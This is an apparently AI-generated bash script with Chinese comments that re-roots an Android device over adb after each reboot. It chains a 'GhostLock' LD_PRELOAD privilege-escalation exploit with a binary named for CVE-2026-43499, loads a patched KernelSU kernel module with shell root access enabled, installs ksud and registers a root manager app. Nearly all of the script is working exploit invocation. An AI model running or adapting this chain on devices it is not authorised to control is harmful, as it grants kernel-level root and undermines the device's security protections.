#!/bin/bash
# [AI-GENERATED] 本文件由 AI（WorkBuddy）生成，仅作个人研究记录。
# 重启后一键恢复（合并版）：
#   GhostLock 提权 与 replicate_load 加载模块放在同一条 shell 调用里一次完成
#   （cve keeper 通道在 exploit 后只存活很短时间，分开调用会失效导致模块加载失败）
#   -> 模块带 allow_shell=1 加载 -> su 可用 -> 注册动态管理器 -> 重启管理器 -> 验证
# 用法： bash post_reboot.sh            (设备需已连接)
#        bash post_reboot.sh --reboot   (先 adb reboot 再跑)
set -u
D=/data/local/tmp
PKG=com.nekosu
adbs() { MSYS_NO_PATHCONV=1 adb shell "$@"; }

if [ "${1:-}" = "--reboot" ]; then
  echo "[0] adb reboot"
  MSYS_NO_PATHCONV=1 adb reboot
  sleep 5
  MSYS_NO_PATHCONV=1 adb wait-for-device
fi

echo "[1/6] wait for boot"
for i in $(seq 1 90); do
  [ "$(adbs getprop sys.boot_completed 2>/dev/null | tr -d '\r')" = "1" ] && break
  sleep 2
done
sleep 2

echo "[2/6] GhostLock exploit + load ko (single shell call)"
adbs "cd $D && KSNITCH_DBG=1 READINESS_PAUSE=1 READINESS_PTE_MB=4096 READINESS_WATCHDOG=1 EXPLOIT_ATTEMPTS=1 P0_ATTEMPT_TIMEOUT_SEC=180 EXPLOIT_ATTEMPT_TIMEOUT_SEC=240 LD_PRELOAD=$D/ghostlock-pdx226.so /system/bin/id 2>&1 | tail -3; echo '== cve chain =='; $D/cve-2026-43499-root -c 'id; echo 1 > /proc/sys/kernel/kptr_restrict; $D/replicate_load $D/kernelsu_fixed.ko 2>&1 | tail -4; grep kernelsu /proc/modules | head -1'" 2>&1

echo "[3/6] check module"
adbs "grep kernelsu /proc/modules | head -1"

echo "[4/6] check su"
adbs "su -c 'id; getenforce' 2>&1" | tail -2

# 用 neko_ksud debug su 管道拿 root shell（不依赖 /system/bin/su；
# allow_shell=1 下 shell uid 被 GRANT_ROOT ioctl 授权，实测稳定）
rosh() { adbs "printf '%s\n' \"$1\" | timeout 30 $D/neko_ksud debug su" 2>&1; }

echo "[5/6] install ksud + register dynamic manager + restart manager + enforcing"
APK=$(adbs "pm path $PKG" | grep -o '/data/app/[^ ]*base.apk' | head -1 | tr -d '\r')
echo "APK=$APK"
if [ -n "$APK" ]; then
  rosh "cp $D/neko_ksud /data/adb/ksud && chmod 755 /data/adb/ksud && mkdir -p /data/adb/ksu/bin && ln -sf /data/adb/ksud /data/adb/ksu/bin/ksud; /data/adb/ksud kernel dynamic-manager set-apk $APK; setenforce 1; am force-stop $PKG; am start -n $PKG/.ui.MainActivity >/dev/null 2>&1; /data/adb/ksud kernel dynamic-manager get; exit" | head -6
fi

echo "[6/6] verify"
adbs "su -c 'id; getenforce' 2>&1" | tail -2
